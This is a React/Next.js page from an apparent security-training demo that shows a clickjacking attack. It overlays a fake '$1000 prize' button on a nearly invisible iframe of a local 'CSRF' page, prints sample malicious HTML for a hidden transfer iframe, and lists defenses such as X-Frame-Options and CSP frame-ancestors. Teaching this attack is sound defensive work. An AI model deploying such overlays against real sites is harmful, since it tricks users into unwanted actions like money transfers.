"use client";

import Link from "next/link";

export default function ClickjackingAttack() {
  return (
    <div className="min-h-screen bg-black text-green-400 p-8 font-mono">
      <div className="max-w-4xl mx-auto">
        <Link href="/" className="text-blue-400 hover:underline mb-4 block">
          ← Back to Attacker Home
        </Link>

        <div className="border-2 border-red-500 p-6 rounded-lg bg-gray-900/50 relative">
          <h1 className="text-3xl font-bold mb-4 text-red-500">
            🖱️ Clickjacking Attack
          </h1>

          <div className="bg-yellow-900/30 border border-yellow-500 p-4 rounded mb-6">
            <h2 className="font-bold mb-2">Attack Scenario:</h2>
            <p className="text-sm">
              User thinks they're clicking "Win $1000!" button, but actually
              clicking hidden "Transfer Money" button in transparent iframe
            </p>
          </div>

          {/* Visible fake content */}
          <div className="relative">
            <div className="text-center p-8 bg-gradient-to-r from-yellow-600 to-orange-600 rounded-lg">
              <h2 className="text-4xl font-bold text-white mb-4">
                🎉 CONGRATULATIONS! 🎉
              </h2>
              <p className="text-xl text-white mb-6">You've won $1000!</p>
              <button className="bg-green-500 hover:bg-green-600 text-white font-bold text-2xl px-12 py-6 rounded-lg shadow-lg">
                Click Here to Claim Prize!
              </button>
            </div>

            {/* Hidden iframe with victim site (opacity very low) */}
            <div className="absolute top-0 left-0 w-full h-full pointer-events-auto">
              <iframe
                src="http://localhost:3000/csrf"
                className="w-full h-full opacity-[0.01] cursor-pointer"
                title="Hidden victim site"
              />
            </div>
          </div>

          <div className="mt-6 bg-gray-800 p-4 rounded border border-green-500">
            <h3 className="font-bold mb-2">Malicious Code:</h3>
            <pre className="text-xs overflow-x-auto bg-black p-3 rounded">
              {`<style>
  .hidden-iframe {
    position: absolute;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    opacity: 0.00001; /* Nearly invisible */
    z-index: 9999;    /* On top */
  }
  
  .fake-button {
    position: absolute;
    /* Positioned under real button */
  }
</style>

<div class="fake-button">
  Click to Win $1000!
</div>

<iframe 
  class="hidden-iframe" 
  src="http://victim-site.com/transfer">
</iframe>

<!-- User clicks on fake button,
     but actually clicks hidden iframe -->`}
            </pre>
          </div>

          <div className="mt-6 bg-blue-900/30 border border-blue-500 p-4 rounded">
            <h3 className="font-bold mb-2 text-blue-400">🛡️ Defense:</h3>
            <ul className="list-disc list-inside space-y-1 text-sm">
              <li>X-Frame-Options: DENY</li>
              <li>Content-Security-Policy: frame-ancestors 'none'</li>
              <li>JavaScript frame-busting code</li>
              <li>Require user confirmation for sensitive actions</li>
            </ul>
          </div>

          <div className="mt-4 bg-red-900/30 border border-red-500 p-4 rounded">
            <p className="text-sm">
              <strong>Note:</strong> Modern browsers and proper headers prevent
              this attack. The iframe above likely shows an error because the
              victim site (should) have X-Frame-Options set.
            </p>
          </div>
        </div>
      </div>
    </div>
  );
}
